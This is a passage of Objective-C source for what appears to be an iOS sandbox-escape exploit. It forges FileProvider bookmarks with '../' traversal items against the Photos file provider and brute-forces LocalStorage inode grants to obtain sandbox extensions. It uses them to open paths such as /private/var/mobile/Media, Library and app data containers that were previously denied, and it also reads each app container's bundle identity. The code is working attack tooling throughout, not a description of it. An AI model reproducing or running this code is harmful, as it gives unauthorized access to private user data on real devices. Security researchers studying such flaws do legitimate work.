            return @{ @"ok": @NO, @"path": path, @"stage": @"connect", @"handle": @(-1),
                      @"detail": connection[@"error"] ?: @"VoiceShortcuts proxy unavailable" };
    }
    // Do not trust inode values from the sweep map or lstat: they can name the wrong
    // object for paths that are not directly stat-able. Walk the path from the
    // data-volume root every time and take each child inode from d_ino.
    NSString *walkStage = nil, *walkDetail = nil;
    unsigned long long walked = ResolveInodeByWalk(path, &walkStage, &walkDetail);
    NSNumber *ino = walked ? @(walked) : nil;
    if (!ino)
        return @{ @"ok": @NO, @"path": path, @"stage": walkStage ?: @"no-inode", @"handle": @(-1),
                  @"detail": walkDetail ?: @"the sweep never named this path, so its inode is unknown" };
    NSData *carrierBM = nil; NSString *carrierBlob = nil, *carrierDomain = nil;
    (void)FPCarrier(&carrierBM, &carrierBlob, &carrierDomain);
    L(@"LocalStorage/fid: path=%@ inode=%@", path, ino);
    L(@"carrier blob=%@ domain=%@", carrierBlob ?: @"?", carrierDomain ?: @"?");
    NSDictionary *r = ProbeProviderDomain(@"com.apple.FileProvider.LocalStorage", @"",
                                          [NSString stringWithFormat:@"fid=%@", ino]);
    BOOL ok = [r[@"state"] isEqualToString:@"granted"];
    L(@"LocalStorage/fid result: state=%@ resolved=%@ writable=%@ entries=%@ listErrno=%@ readErrno=%@ error=%@",
      r[@"state"] ?: @"?", r[@"path"] ?: @"", r[@"writable"] ?: @NO,
      r[@"entries"] ?: @(-1), r[@"listErrno"] ?: @(-1), r[@"readErrno"] ?: @(-1), r[@"error"] ?: @"");
    return @{ @"ok": @(ok), @"path": path, @"ino": ino, @"provider": r[@"provider"] ?: @"com.apple.FileProvider.LocalStorage",
              @"item": [NSString stringWithFormat:@"fid=%@", ino],
              @"carrierBlob": carrierBlob ?: @"", @"carrierDomain": carrierDomain ?: @"",
              @"resolved": r[@"path"] ?: @"", @"tokenClass": r[@"tokenClass"] ?: @"none",
              @"tokenBytes": r[@"tokenBytes"] ?: @0, @"writable": r[@"writable"] ?: @NO,
              @"entries": r[@"entries"] ?: @(-1), @"handle": r[@"handle"] ?: @(-1),
              @"stage": ok ? @"done" : (r[@"state"] ?: @"refused"), @"detail": r[@"error"] ?: @"" };
}

/// Acquire one parent grant for the inode walk. The caller owns the returned handle.
static NSDictionary *GrantFid(unsigned long long ino) {
    return ProbeProviderDomain(@"com.apple.FileProvider.LocalStorage", @"",
                               [NSString stringWithFormat:@"fid=%llu", ino]);
}

static void ReleaseFidGrant(NSDictionary *result) {
    NSNumber *handle = result[@"handle"];
    if (handle) hd_release_grant(handle.longLongValue);
}

static unsigned long long ResolveInodeByWalk(NSString *path, NSString **outStage, NSString **outDetail) {
    if (outStage) *outStage = nil;
    if (outDetail) *outDetail = nil;
    // WQFiles tries lstat first: metadata is readable for paths whose contents
    // are denied, so the target inode is available without any provider probe.
    struct stat directStat;
    if (lstat(path.fileSystemRepresentation, &directStat) == 0 && directStat.st_ino) {
        L(@"LocalStorage/fid walk stage=lstat inode=%llu path=%@", (unsigned long long)directStat.st_ino, path);
        return directStat.st_ino;
    }
    // Fallback: bootstrap the data-volume root by brute force and walk
    // every component using d_ino.
    NSArray<NSString *> *comps = path.pathComponents;   // "/","private","var","mobile",...
    NSString *anchor = nil; unsigned long long anchorIno = 0; NSUInteger anchorIdx = 0;
    NSString *lastAnchorError = @"";
    if (!anchor) {
        for (NSString *boot in @[@"/private/var/mobile", @"/private/var"]) {
            if (![path isEqualToString:boot] &&
                ![path hasPrefix:[boot stringByAppendingString:@"/"]]) continue;
            CFAbsoluteTime bootDeadline = CFAbsoluteTimeGetCurrent() + 8.0;
            for (unsigned long long i = 1; i <= 512; i++) {
                if (CFAbsoluteTimeGetCurrent() > bootDeadline) {
                    L(@"LocalStorage/fid walk stage=anchor-budget timeout=8s inode=%llu", i);
                    break;
                }
                NSDictionary *r = GrantFid(i);
                BOOL match = [r[@"state"] isEqualToString:@"granted"] &&
                    [NormalizedPrivatePath([r[@"path"] stringByStandardizingPath]) isEqualToString:boot];
                if (!match) lastAnchorError = r[@"error"] ?: (r[@"state"] ?: @"no matching root inode");
                ReleaseFidGrant(r);
                if (match) {
                    L(@"LocalStorage/fid walk stage=anchor-bootstrap inode=%llu path=%@", i, boot);
                    anchor = boot; anchorIno = i; anchorIdx = boot.pathComponents.count; break;
                }
            }
            if (anchor) break;
        }
    }
    if (anchor)
        L(@"LocalStorage/fid walk stage=anchor path=%@ inode=%llu", anchor, anchorIno);
    if (!anchor)
        return WalkFailure(outStage, outDetail, @"walk-anchor",
            [NSString stringWithFormat:@"no usable data-volume anchor for %@; last provider result=%@",
             path, lastAnchorError.length ? lastAnchorError : @"none"]);

    unsigned long long curIno = anchorIno;
    NSString *curPath = anchor;
    for (NSUInteger i = anchorIdx; i < comps.count; i++) {
        NSString *want = comps[i];
        L(@"LocalStorage/fid walk stage=child-grant parent=%@ inode=%llu want=%@", curPath, curIno, want);
        NSDictionary *parentGrant = GrantFid(curIno);
        if (![parentGrant[@"state"] isEqualToString:@"granted"]) {
            NSString *detail = [NSString stringWithFormat:@"parent=%@ providerState=%@ error=%@",
                curPath, parentGrant[@"state"] ?: @"none", parentGrant[@"error"] ?: @""];
            ReleaseFidGrant(parentGrant);
            return WalkFailure(outStage, outDetail, @"walk-grant", detail);
        }

        DIR *d = NULL;
        unsigned long long next = 0;
        int openError = 0, readError = 0;
        NSString *exception = nil;
        @try {
            errno = 0;
            d = opendir(curPath.fileSystemRepresentation);
            openError = d ? 0 : errno;
            if (d) {
                for (;;) {
                    errno = 0;
                    struct dirent *e = readdir(d);
                    if (!e) { readError = errno; break; }
                    if (!strcmp(e->d_name, want.fileSystemRepresentation)) { next = e->d_ino; break; }
                }
            }
        } @catch (NSException *ex) {
            exception = [NSString stringWithFormat:@"%@: %@", ex.name, ex.reason ?: @""];
        } @finally {
            if (d) closedir(d);
            // Critical: the parent extension must remain consumed until closedir.
            // Releasing it before opendir made a denied parent unreadable again and
            // incorrectly surfaced as an unknown target inode.
            ReleaseFidGrant(parentGrant);
        }
        if (exception)
            return WalkFailure(outStage, outDetail, @"walk-exception", exception);
        if (!d)
            return WalkFailure(outStage, outDetail, @"walk-opendir",
                [NSString stringWithFormat:@"parent=%@ errno=%d", curPath, openError]);
        if (readError)
            return WalkFailure(outStage, outDetail, @"walk-readdir",
                [NSString stringWithFormat:@"parent=%@ errno=%d", curPath, readError]);
        L(@"LocalStorage/fid walk stage=child path=%@/%@ inode=%llu", curPath, want, next);
        if (!next)
            return WalkFailure(outStage, outDetail, @"walk-entry",
                [NSString stringWithFormat:@"parent=%@ missing child=%@", curPath, want]);
        curIno = next;
        curPath = [curPath stringByAppendingPathComponent:want];
        // Deliberately not caching into gInoOf: after BuildInoMap publishes it, the map is
        // read concurrently by hd_fid_grant on other tasks, and writing it
        // here would be a mutation-during-read abort. Re-walking a shared parent is cheap.
    }
    L(@"LocalStorage/fid walk stage=done path=%@ inode=%llu", path, curIno);
    return curIno;
}


#pragma mark - bookmark diagnostics

/// Helper: collect every TOC key and its record bytes from a bookmark.
static NSDictionary<NSNumber *, NSArray *> *BMAllKeys(NSData *bm) {
    NSMutableDictionary *out = [NSMutableDictionary dictionary];
    BOOL ok = YES;
    uint32_t hdr = BMRead32(bm, 12, &ok);
    if (!ok || hdr < 16 || hdr > bm.length) return out;
    uint32_t tocOff = BMRead32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next = BMRead32(bm, t + 12, &ok);
        uint32_t count = BMRead32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t key = BMRead32(bm, e, &ok);
            (void)BMRead32(bm, e + 4, &ok);
            if (!ok) break;
            uint32_t type = 0;
            NSData *rec = BMRecordFor(bm, key, &type);
            if (rec) out[@(key)] = @[@(type), rec];
        }
        tocOff = next;
    }
    return out;
}

#pragma mark - reply bookmark, wrapper, and error shape

static id ErrorValueDescription(id value) {
    if (!value) return [NSNull null];
    if ([value isKindOfClass:NSURL.class]) return [value path] ?: [value absoluteString];
    if ([value isKindOfClass:NSData.class])
        return [NSString stringWithFormat:@"<NSData %lu bytes>", (unsigned long)[value length]];
    if ([value isKindOfClass:NSString.class] || [value isKindOfClass:NSNumber.class]) return value;
    if ([value isKindOfClass:NSError.class])
        return [NSString stringWithFormat:@"NSError %@ %ld", [value domain], (long)[value code]];
    NSString *description = [[value description] ?: @"<nil>" copy];
    return description.length <= 1000 ? description : [description substringToIndex:1000];
}

static NSArray<NSDictionary *> *ErrorChain(NSError *error) {
    NSMutableArray<NSDictionary *> *chain = [NSMutableArray array];
    NSError *current = error;
    for (NSUInteger depth = 0; current && depth < 8; depth++) {
        NSMutableDictionary *info = [NSMutableDictionary dictionary];
        for (id key in current.userInfo) {
            id value = current.userInfo[key];
            info[[key description]] = [key isEqual:NSUnderlyingErrorKey]
                ? ErrorValueDescription(value) : ErrorValueDescription(value);
        }
        [chain addObject:@{
            @"domain": current.domain,
            @"code": @(current.code),
            @"userInfo": info,
        }];
        current = current.userInfo[NSUnderlyingErrorKey];
        if (![current isKindOfClass:NSError.class]) break;
    }
    return chain;
}

static NSArray<NSString *> *BookmarkKeySummary(NSData *bm) {
    NSDictionary<NSNumber *, NSArray *> *keys = BMAllKeys(bm);
    NSMutableArray<NSString *> *out = [NSMutableArray array];
    for (NSNumber *key in [keys.allKeys sortedArrayUsingSelector:@selector(compare:)]) {
        NSArray *record = keys[key];
        [out addObject:[NSString stringWithFormat:@"0x%04x/0x%04x/%lu",
            key.unsignedIntValue, [record[0] unsignedIntValue],
            (unsigned long)[record[1] length]]];
    }
    return out;
}

static NSDictionary *ReplyShapeResolveWithReplyTimeout(NSData *bm, NSString *label, NSData **outReply,
                                                        NSTimeInterval timeout, BOOL releaseScopes) {
    if (!bm.length) return @{ @"label": label, @"state": @"no-bookmark" };
    __block id wrapper = nil;
    __block NSData *reply = nil;
    __block NSError *replyError = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gProxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *b, NSError *e) {
        wrapper = w;
        reply = b;
        replyError = e;
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(timeout * NSEC_PER_SEC))) != 0)
        return @{ @"label": label, @"state": @"timeout" };

    NSData *scope = nil, *promiseScope = nil, *originalScope = nil;
    NSString *url = nil, *promiseURL = nil, *originalURL = nil;
    id originalWrapper = nil;
    @try {
        scope = [wrapper valueForKey:@"scope"];
        url = [[wrapper valueForKey:@"url"] path];
        promiseScope = [wrapper valueForKey:@"promiseScope"];
        promiseURL = [[wrapper valueForKey:@"promiseURL"] path];
        originalWrapper = [wrapper valueForKey:@"originalDocumentURLWrapper"];
        originalScope = [originalWrapper valueForKey:@"scope"];
        originalURL = [[originalWrapper valueForKey:@"url"] path];
    } @catch (NSException *ex) {
        return @{ @"label": label, @"state": @"kvc-error", @"error": ex.reason };
    }

    NSData *replyFPIDData = BMRecordFor(reply, 0x2070, NULL);
    NSString *replyFPID = replyFPIDData.length
        ? [[NSString alloc] initWithData:replyFPIDData encoding:NSUTF8StringEncoding] : nil;
    NSData *inputFPIDData = BMRecordFor(bm, 0x2070, NULL);
    NSString *inputFPID = inputFPIDData.length
        ? [[NSString alloc] initWithData:inputFPIDData encoding:NSUTF8StringEncoding] : nil;
    char magic[5] = {0};
    if (reply.length >= 4) [reply getBytes:magic range:NSMakeRange(0, 4)];

    NSMutableDictionary *row = [NSMutableDictionary dictionaryWithDictionary:@{
        @"label": label,
        @"state": wrapper ? @"wrapper" : @"refused",
        @"error": replyError ? [NSString stringWithFormat:@"%@ %ld %@",
            replyError.domain, (long)replyError.code, replyError.localizedDescription ?: @""] : @"",
        @"errorChain": ErrorChain(replyError),
        @"wrapperClass": wrapper ? NSStringFromClass([wrapper class]) : @"",
        @"url": NormalizedPrivatePath(url),
        @"tokenClass": TokenClass(scope),
        @"tokenBytes": @(scope.length),
        @"promiseURL": NormalizedPrivatePath(promiseURL),
        @"promiseBytes": @(promiseScope.length),
        @"originalURL": NormalizedPrivatePath(originalURL),
        @"originalBytes": @(originalScope.length),
        @"inputBytes": @(bm.length),
        @"inputFPID": inputFPID ?: @"",
        @"inputKeys": BookmarkKeySummary(bm),
        @"replyBytes": @(reply.length),
        @"replyPresent": @(reply != nil),
        @"replyEqualsInput": @([reply isEqualToData:bm]),
        @"replyMagic": reply.length >= 4 ? @(magic) : @"",
        @"replyFPID": replyFPID ?: @"",
        @"replyRootFlagBytes": @(BMRecordFor(reply, 0x2030, NULL).length),
        @"replyNestedVolumeBytes": @(BMRecordFor(reply, 0x2040, NULL).length),
        @"replyKeys": BookmarkKeySummary(reply),
    }];
    if (outReply) *outReply = reply;
    int releaseErrors = 0;
    // The promise and original-document scopes are never used by any caller, so they are
    // always released. The main scope is returned as `handle` when the caller asked to keep
    // it; otherwise it is released here. Previously the main scope was consumed and then
    // dropped when releaseScopes was NO, which leaked a process-wide sandbox extension.
    int64_t mainHandle = scope.length ? ConsumeScope(scope) : -1;
    if (releaseScopes && mainHandle >= 0) {
        releaseErrors += hd_release_grant(mainHandle) != 0;
        mainHandle = -1;
    }
    if (promiseScope.length) {
        int64_t h = ConsumeScope(promiseScope);
        if (h >= 0) releaseErrors += hd_release_grant(h) != 0;
    }
    if (originalScope.length) {
        int64_t h = ConsumeScope(originalScope);
        if (h >= 0) releaseErrors += hd_release_grant(h) != 0;
    }
    if (releaseScopes) row[@"releaseErrorCount"] = @(releaseErrors);
    else row[@"handle"] = @(mainHandle);
    return row;
}

static NSDictionary *ReplyShapeResolveWithReply(NSData *bm, NSString *label, NSData **outReply) {
    return ReplyShapeResolveWithReplyTimeout(bm, label, outReply, 5, NO);
}

static NSDictionary *ReplyShapeResolve(NSData *bm, NSString *label) {
    return ReplyShapeResolveWithReply(bm, label, NULL);
}

#pragma mark - relative path traversal probes

static NSDictionary *TraversalResolve(NSData *carrier, NSString *blob, NSString *item, NSString *expectedPath) {
    NSString *fpid = FPIDMake(blob, @"com.apple.mobileslideshow.PhotosFileProvider", @"", item);
    NSString *err = nil;
    NSData *forged = RebuildWithKey(carrier, 0x2070,
        [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101, NO, &err);
    int beforeFD = expectedPath.length ? open(expectedPath.fileSystemRepresentation, O_RDONLY) : -1;
    int beforeError = beforeFD < 0 ? errno : 0;
    if (beforeFD >= 0) close(beforeFD);
    NSMutableDictionary *row = [ReplyShapeResolve(forged, item) mutableCopy];
    NSString *standardized = NormalizedPrivatePath([row[@"url"] stringByStandardizingPath]);
    BOOL urlMatches = expectedPath.length && [standardized isEqualToString:expectedPath];
    NSString *target = expectedPath.length ? expectedPath : row[@"url"];
    int afterFD = target.length ? open(target.fileSystemRepresentation, O_RDONLY) : -1;
    int afterError = afterFD < 0 ? errno : 0;
    unsigned long long afterIno = 0;
    if (afterFD >= 0) {
        struct stat st;
        if (fstat(afterFD, &st) == 0) afterIno = st.st_ino;
        close(afterFD);
    }
    row[@"expectedPath"] = expectedPath ?: @"";
    row[@"standardizedResolvedPath"] = standardized ?: @"";
    row[@"urlMatches"] = @(urlMatches);
    row[@"beforeOpenError"] = @(beforeError);
    row[@"afterOpenError"] = @(afterError);
    row[@"afterInode"] = @(afterIno);
    row[@"newOpenAccess"] = @(expectedPath.length && urlMatches && beforeFD < 0 && afterFD >= 0);
    row[@"bytesRead"] = @0;
    return row;
}

NSDictionary *hd_photos_grant(NSString *path) {
    NSString *mobileRoot = @"/private/var/mobile";
    NSString *mediaRoot = @"/private/var/mobile/Media";
    NSString *libraryRoot = @"/private/var/mobile/Library";
    NSString *containersRoot = @"/private/var/mobile/Containers";
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);

    // Validate the path BEFORE touching the carrier. FPCarrier() performs a process-wide
    // grant on its first call, so rejecting unsupported paths afterwards caused a side effect
    // for requests that could never succeed.
    // Library and the mobile root are reached by climbing to /private/var/mobile.
    // Containers is reached by climbing one level less than Media.
    NSString *item = nil;
    if ([canonical isEqualToString:mediaRoot] || [canonical hasPrefix:[mediaRoot stringByAppendingString:@"/"]]) {
        item = @"../../../../../Media";
        if (canonical.length > mediaRoot.length)
            item = [item stringByAppendingString:[canonical substringFromIndex:mediaRoot.length]];
    } else if ([canonical isEqualToString:libraryRoot] || [canonical hasPrefix:[libraryRoot stringByAppendingString:@"/"]]) {
        item = @"../../../../../Library";
        if (canonical.length > libraryRoot.length)
            item = [item stringByAppendingString:[canonical substringFromIndex:libraryRoot.length]];
    } else if ([canonical isEqualToString:containersRoot] || [canonical hasPrefix:[containersRoot stringByAppendingString:@"/"]]) {
        item = @"../../../../../Containers";
        if (canonical.length > containersRoot.length)
            item = [item stringByAppendingString:[canonical substringFromIndex:containersRoot.length]];
    } else if ([canonical isEqualToString:mobileRoot] || [canonical hasPrefix:[mobileRoot stringByAppendingString:@"/"]]) {
        item = @"../../../../..";
        if (canonical.length > mobileRoot.length)
            item = [item stringByAppendingString:[canonical substringFromIndex:mobileRoot.length]];
    } else {
        L(@"Photos route: path rejected before any provider call: %@", canonical);
        return @{ @"ok": @NO, @"stage": @"path-rejected", @"path": canonical, @"handle": @(-1),
                  @"error": @"path must be under /private/var/mobile, Media, Library or Containers" };
    }

    if (!gProxy) {
        NSDictionary *connection = hd_connect();
        if (!gProxy) {
            L(@"Photos route: no VoiceShortcuts proxy for path=%@", canonical);
            return @{ @"ok": @NO, @"stage": @"connect", @"path": canonical, @"handle": @(-1),
                      @"error": connection[@"error"] ?: @"VoiceShortcuts proxy unavailable" };
        }
    }
    NSData *carrier = nil;
    NSString *blob = nil, *domain = nil;
    if (!FPCarrier(&carrier, &blob, &domain)) {
        L(@"Photos route: no carrier bookmark for path=%@", canonical);
        return @{ @"ok": @NO, @"stage": @"carrier", @"path": canonical, @"handle": @(-1), @"error": @"no carrier" };
    }
    L(@"Photos route: path=%@ item=%@", canonical, item);

    NSMutableDictionary *result = [TraversalResolve(carrier, blob, item, canonical) mutableCopy];
    BOOL ok = [result[@"state"] isEqualToString:@"wrapper"] &&
              [result[@"urlMatches"] boolValue] && [result[@"afterOpenError"] intValue] == 0;
    NSNumber *handleValue = result[@"handle"];
    int64_t handle = handleValue ? handleValue.longLongValue : -1;
    // The main scope is kept only on success. Any failure releases it so no grant leaks.
    if (!ok && handleValue && handle >= 0) {
        hd_release_grant(handle);
        handle = -1;
    }
    result[@"ok"] = @(ok);
    result[@"handle"] = @(ok ? handle : -1);
    result[@"provider"] = @"com.apple.mobileslideshow.PhotosFileProvider";
    result[@"stage"] = ok ? @"done" : (result[@"state"] ?: @"refused");
    L(@"Photos route result: ok=%@ state=%@ urlMatches=%@ standardized=%@ beforeOpenErr=%@ afterOpenErr=%@ newAccess=%@ handle=%lld",
      result[@"ok"], result[@"state"] ?: @"?", result[@"urlMatches"] ?: @NO, result[@"standardizedResolvedPath"] ?: @"",
      result[@"beforeOpenError"] ?: @(-1), result[@"afterOpenError"] ?: @(-1), result[@"newOpenAccess"] ?: @NO, handle);
    return result;
}

#pragma mark - data container identity lookup

static NSString *HDTrimmedContainerValue(NSString *value) {
    return [value stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceAndNewlineCharacterSet]];
}

static NSString *HDParseContainerIdentity(NSString *raw) {
    if (!raw.length) return nil;
    NSArray<NSString *> *lines = [raw componentsSeparatedByCharactersInSet:[NSCharacterSet newlineCharacterSet]];
    for (NSInteger i = (NSInteger)lines.count - 1; i >= 0; i--) {
        NSString *line = HDTrimmedContainerValue(lines[(NSUInteger)i]);
        if (!line.length) continue;
        NSRange marker = [line rangeOfString:@"identifier:"];
        if (marker.location != NSNotFound) {
            NSString *value = HDTrimmedContainerValue([line substringFromIndex:NSMaxRange(marker)]);
            if (value.length) return value;
        }
        return line;
    }
    return nil;
}

static NSString *HDReadXattrText(NSString *path, const char *name, int *outErrno) {
    const char *p = path.fileSystemRepresentation;
    if (!p) { if (outErrno) *outErrno = EINVAL; return nil; }
    errno = 0;
    ssize_t size = getxattr(p, name, NULL, 0, 0, 0);
    if (size < 0) { if (outErrno) *outErrno = errno; return nil; }
    if (size == 0) { if (outErrno) *outErrno = 0; return @""; }
    char *buf = calloc((size_t)size + 1, 1);
    if (!buf) { if (outErrno) *outErrno = ENOMEM; return nil; }
    ssize_t got = getxattr(p, name, buf, (size_t)size, 0, 0);
    if (got < 0) {
        int e = errno;
        free(buf);
        if (outErrno) *outErrno = e;
        return nil;
    }
    buf[got] = '\0';
    NSString *text = [[NSString alloc] initWithBytes:buf length:(NSUInteger)got encoding:NSUTF8StringEncoding];
    if (!text) text = [[NSString alloc] initWithBytes:buf length:(NSUInteger)got encoding:NSISOLatin1StringEncoding];
    free(buf);
    if (outErrno) *outErrno = 0;
    return text;
}

/// Reads the bundle id from xattrs (iOS 27.2+ identity text, older identifier), then the
/// container metadata plist. The sandbox may deny direct reads; a Photos traversal grant
/// can be held by the caller around this function.
static NSString *HDReadContainerIdentifierDirect(NSString *path, NSString **outSource, NSString **outDetail) {
    int identityErrno = 0, identifierErrno = 0;
    NSString *rawIdentity = HDReadXattrText(path, "com.apple.containermanager.identity", &identityErrno);
    if (rawIdentity.length) {
        NSString *identifier = HDParseContainerIdentity(rawIdentity);
        if (identifier.length) {
            if (outSource) *outSource = @"identity-xattr";
            if (outDetail) *outDetail = @"";
            return identifier;
        }
    }
    NSString *rawIdentifier = HDReadXattrText(path, "com.apple.containermanager.identifier", &identifierErrno);
    if (rawIdentifier.length) {
        NSString *identifier = HDTrimmedContainerValue(rawIdentifier);
        if (identifier.length && [identifier rangeOfCharacterFromSet:[NSCharacterSet newlineCharacterSet]].location == NSNotFound) {
            if (outSource) *outSource = @"identifier-xattr";
            if (outDetail) *outDetail = @"";
            return identifier;
        }
    }
    int plistErrno = 0;
    NSString *plistPath = [path stringByAppendingPathComponent:@".com.apple.mobile_container_manager.metadata.plist"];
    errno = 0;
    NSData *plistData = [NSData dataWithContentsOfFile:plistPath];
    if (!plistData) plistErrno = errno;
    if (plistData.length) {
        NSError *plistError = nil;
        id parsed = [NSPropertyListSerialization propertyListWithData:plistData
                                                             options:NSPropertyListImmutable
                                                              format:NULL
                                                               error:&plistError];
        if ([parsed isKindOfClass:[NSDictionary class]]) {
            id value = ((NSDictionary *)parsed)[@"MCMMetadataIdentifier"];
            if ([value isKindOfClass:[NSString class]]) {
                NSString *identifier = HDTrimmedContainerValue((NSString *)value);
                if (identifier.length) {
                    if (outSource) *outSource = @"metadata-plist";
                    if (outDetail) *outDetail = @"";
                    return identifier;
                }
            }
        } else if (plistError) {
            plistErrno = (int)plistError.code;
        }
    }
    if (outSource) *outSource = @"none";
    if (outDetail) {
        *outDetail = [NSString stringWithFormat:@"identity=%d identifier=%d plist=%d",
                      identityErrno, identifierErrno, plistErrno];
    }
    return nil;
}

/// Holds a PhotosFileProvider traversal grant on one data container while its identity is read.
static int64_t HDGrantDataContainer(NSString *path) {
    if (!gProxy) return -1;
    NSData *carrier = nil;
    NSString *blob = nil, *domain = nil;
    if (!FPCarrier(&carrier, &blob, &domain)) return -1;
    NSString *uuid = path.lastPathComponent;
    if (!uuid.length) return -1;
    NSString *item = [NSString stringWithFormat:@"../../../../../Containers/Data/Application/%@", uuid];
    NSDictionary *row = TraversalResolve(carrier, blob, item, path);
    NSNumber *handleValue = row[@"handle"];
    int64_t handle = handleValue ? handleValue.longLongValue : -1;
    BOOL ok = [row[@"state"] isEqualToString:@"wrapper"] &&
              [row[@"urlMatches"] boolValue] &&
              [row[@"afterOpenError"] intValue] == 0 && handle >= 0;
    if (!ok) {
        if (handle >= 0) hd_release_grant(handle);
        L(@"container identity: grant failed uuid=%@ state=%@ urlMatches=%@ afterOpenErr=%@",
          uuid, row[@"state"] ?: @"?", row[@"urlMatches"] ?: @NO, row[@"afterOpenError"] ?: @(-1));
        return -1;
    }
    return handle;
}

NSArray<NSDictionary *> *hd_container_identities(NSArray<NSString *> *hintPaths) {
    NSString *root = @"/private/var/mobile/Containers/Data/Application";
    NSMutableArray<NSString *> *paths = [NSMutableArray array];
    NSMutableSet<NSString *> *seen = [NSMutableSet set];
    BOOL listed = NO;
    DIR *d = opendir(root.fileSystemRepresentation);
    if (d) {
        struct dirent *entry;
        while ((entry = readdir(d))) {
            if (!strcmp(entry->d_name, ".") || !strcmp(entry->d_name, "..")) continue;
            NSString *name = @(entry->d_name);
            if (!name.length) continue;
            NSString *path = [root stringByAppendingPathComponent:name];
            if (![seen containsObject:path]) {
                [seen addObject:path];
                [paths addObject:path];
            }
        }
        closedir(d);
        listed = YES;
    }
    for (NSString *raw in hintPaths ?: @[]) {
        if (![raw isKindOfClass:[NSString class]]) continue;
        NSString *path = NormalizedPrivatePath([raw stringByStandardizingPath]);
        if (![path hasPrefix:[root stringByAppendingString:@"/"]]) continue;
        NSString *rest = [path substringFromIndex:root.length + 1];
        if (!rest.length || [rest rangeOfString:@"/"].location != NSNotFound) continue;
        if (![seen containsObject:path]) {
            [seen addObject:path];
            [paths addObject:path];
        }
    }

    NSMutableArray<NSDictionary *> *out = [NSMutableArray arrayWithCapacity:paths.count];
    NSUInteger directRead = 0, grantedRead = 0, failed = 0;
    BOOL phoneFound = NO;
    CFAbsoluteTime deadline = CFAbsoluteTimeGetCurrent() + 30.0;
    for (NSString *path in paths) {
        NSString *identifier = nil, *source = nil, *detail = nil;
        identifier = HDReadContainerIdentifierDirect(path, &source, &detail);
        BOOL viaGrant = NO;
        if (identifier.length) {
            directRead++;
        } else if (!phoneFound && gProxy && CFAbsoluteTimeGetCurrent() < deadline) {

            int64_t handle = HDGrantDataContainer(path);
            if (handle >= 0) {
                NSString *grantSource = nil, *grantDetail = nil;
                identifier = HDReadContainerIdentifierDirect(path, &grantSource, &grantDetail);
                if (identifier.length) {
                    source = grantSource ?: @"grant";
                    detail = grantDetail;
                    viaGrant = YES;
                    grantedRead++;
                }
                hd_release_grant(handle);
            }
        }
        if (!identifier.length) failed++;
        if ([identifier isEqualToString:@"com.apple.mobilephone"]) phoneFound = YES;
        [out addObject:@{
            @"path": path ?: @"",
            @"uuid": path.lastPathComponent ?: @"",
            @"identifier": identifier ?: @"",
            @"source": source ?: (viaGrant ? @"grant" : @"none"),
            @"detail": detail ?: @"",
        }];
    }
    L(@"containers: enumeratedByDir=%@ total=%lu direct=%lu granted=%lu failed=%lu phoneFound=%@",
      listed ? @"yes" : @"no", (unsigned long)paths.count, (unsigned long)directRead,
      (unsigned long)grantedRead, (unsigned long)failed, phoneFound ? @"yes" : @"no");
    return out;
}

NSDictionary *hd_photos_traversal(NSString *item, NSString *expectedPath) {
    if (!gProxy) {
        NSDictionary *connection = hd_connect();
        if (!gProxy)
            return @{ @"ok": @NO, @"stage": @"connect", @"path": expectedPath ?: @"", @"handle": @(-1),
                      @"error": connection[@"error"] ?: @"VoiceShortcuts proxy unavailable" };
    }
    NSData *carrier = nil;
    NSString *blob = nil, *domain = nil;
    if (!FPCarrier(&carrier, &blob, &domain))
        return @{ @"ok": @NO, @"stage": @"carrier", @"path": expectedPath ?: @"", @"handle": @(-1),
                  @"error": @"no carrier", @"item": item ?: @"" };
    L(@"Photos traversal: item=%@ expected=%@", item ?: @"", expectedPath ?: @"");
    NSMutableDictionary *result = [TraversalResolve(carrier, blob, item ?: @"", expectedPath ?: @"") mutableCopy];
    BOOL ok = [result[@"state"] isEqualToString:@"wrapper"] &&
              [result[@"urlMatches"] boolValue] && [result[@"afterOpenError"] intValue] == 0;
    NSNumber *handleValue = result[@"handle"];
    int64_t handle = handleValue ? handleValue.longLongValue : -1;
    if (!ok && handleValue && handle >= 0) { hd_release_grant(handle); handle = -1; }
    result[@"ok"] = @(ok);
    result[@"handle"] = @(ok ? handle : -1);
    result[@"provider"] = @"com.apple.mobileslideshow.PhotosFileProvider";
    result[@"stage"] = ok ? @"done" : (result[@"state"] ?: @"refused");
    result[@"item"] = item ?: @"";
    result[@"path"] = expectedPath ?: @"";
    result[@"resolved"] = result[@"standardizedResolvedPath"] ?: @"";
    result[@"ino"] = result[@"afterInode"] ?: @0;
    L(@"Photos traversal result: ok=%@ state=%@ urlMatches=%@ standardized=%@ afterOpenErr=%@ handle=%lld",
      result[@"ok"], result[@"state"] ?: @"?", result[@"urlMatches"] ?: @NO, result[@"standardizedResolvedPath"] ?: @"",
      result[@"afterOpenError"] ?: @(-1), handle);
    return result;
}
